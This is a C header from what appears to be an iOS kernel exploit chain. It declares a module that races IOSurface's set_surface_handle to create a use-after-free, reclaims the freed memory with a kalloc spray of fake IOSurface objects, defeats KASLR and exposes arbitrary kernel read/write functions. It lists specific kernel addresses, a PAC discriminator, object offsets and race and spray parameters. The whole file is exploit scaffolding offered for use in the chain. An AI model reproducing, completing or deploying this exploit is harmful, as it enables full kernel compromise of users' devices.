#ifndef HANDLE_KRW_H
#define HANDLE_KRW_H

#include <stdint.h>
#include <stdbool.h>

// IOSurface Handle Race → Kernel R/W Primitive
//
// Reversed from IOSurface_2701 binary (iOS 27.0.1 / A18 Pro):
//   set_surface_handle @ 0xfffffff00a352500
//   Non-atomic ldr/str on handle slot — no ldaxr/stxr, no CAS, no lock.
//
// Handle table layout (IOSurfaceRoot object):
//   +0x108: void **handle_table   (PAC-signed pointer array)
//   +0x110: uint32_t handle_count
//   +0x128: uint32_t handle_max
//   Entry: 8 bytes (PAC-signed ptr, discriminator 0xf69b)
//
// Attack:
//   1. Race set_surface_handle on two threads → one surface "lost"
//   2. "Lost" surface freed but still referenced → UAF
//   3. Spray kalloc to reclaim freed memory with controlled data
//   4. Read/write through dangling surface → kernel R/W
//
// This module provides kernel R/W primitives (kread64/kwrite64)
// that plug into the chain's kexec_primitives_t interface.

#define HANDLE_PAC_DISC         0xf69b
#define IOSURFACE_HANDLE_TABLE  0x108
#define IOSURFACE_HANDLE_COUNT  0x110
#define IOSURFACE_HANDLE_MAX    0x128

// IOSurface kernel object layout (partial, from binary analysis)
// Object lives in kalloc.1024 (~0x358 bytes)
#define IOSURF_KOBJ_SIZE        0x358
#define IOSURF_KALLOC_ZONE      1024

// Key offsets within IOSurface kernel object
#define IOSURF_OFF_VTABLE       0x00
#define IOSURF_OFF_RETAINCOUNT  0x08
#define IOSURF_OFF_FLAGS        0x10
#define IOSURF_OFF_SURFACEID    0x18
#define IOSURF_OFF_WIDTH        0x50
#define IOSURF_OFF_HEIGHT       0x54
#define IOSURF_OFF_BPR          0x58
#define IOSURF_OFF_BPE          0x5c
#define IOSURF_OFF_ALLOCSIZE    0x68
#define IOSURF_OFF_ADDRESS      0x70
#define IOSURF_OFF_PLANEINFO    0x80
#define IOSURF_OFF_PLANECOUNT   0xa0

// Spray payload layout for fake IOSurface
// We place a controlled "address" field so that IOSurface
// lock/read operations access memory at our chosen address.
#define FAKE_ADDR_OFFSET        IOSURF_OFF_ADDRESS
#define FAKE_SIZE_OFFSET        IOSURF_OFF_ALLOCSIZE
#define FAKE_WIDTH_OFFSET       IOSURF_OFF_WIDTH
#define FAKE_HEIGHT_OFFSET      IOSURF_OFF_HEIGHT

#define HANDLE_KRW_SPRAY_COUNT  512
#define HANDLE_KRW_RACE_THREADS 8
#define HANDLE_KRW_POOL_SIZE    8
#define HANDLE_KRW_MAX_ATTEMPTS 15
#define HANDLE_KRW_RACE_US      2500000
#define HANDLE_KRW_LOG_SIZE     16384

typedef enum {
    HKRW_OK = 0,
    HKRW_ERR_PREFLIGHT,
    HKRW_ERR_RACE_FAILED,
    HKRW_ERR_SPRAY_FAILED,
    HKRW_ERR_REALLOC_FAILED,
    HKRW_ERR_KASLR_FAILED,
    HKRW_ERR_PRIMITIVE_FAILED,
} handle_krw_result_t;

typedef struct {
    handle_krw_result_t status;

    // Race stats
    int  race_attempts;
    int  race_wins;
    bool dangling_captured;

    // KASLR
    bool     kaslr_defeated;
    uint64_t kernel_slide;
    uint64_t kernel_base;
    uint64_t kobj_addr;

    // Primitives
    bool kread_ok;
    bool kwrite_ok;

    uint64_t elapsed_ms;

    int  logbuf_len;
    char logbuf[HANDLE_KRW_LOG_SIZE];
} handle_krw_state_t;

// Initialize kernel R/W via IOSurface handle race.
// On success, registers primitives in g_kexec.
handle_krw_result_t handle_krw_init(handle_krw_state_t *state);

// Read 64-bit value from kernel virtual address.
// Requires handle_krw_init() success.
uint64_t handle_krw_read64(uint64_t kaddr);

// Write 64-bit value to kernel virtual address.
void handle_krw_write64(uint64_t kaddr, uint64_t value);

// Read buffer from kernel.
void handle_krw_read_buf(uint64_t kaddr, void *buf, size_t len);

// Write buffer to kernel.
void handle_krw_write_buf(uint64_t kaddr, const void *buf, size_t len);

// Cleanup: release all held resources.
void handle_krw_cleanup(void);

#endif
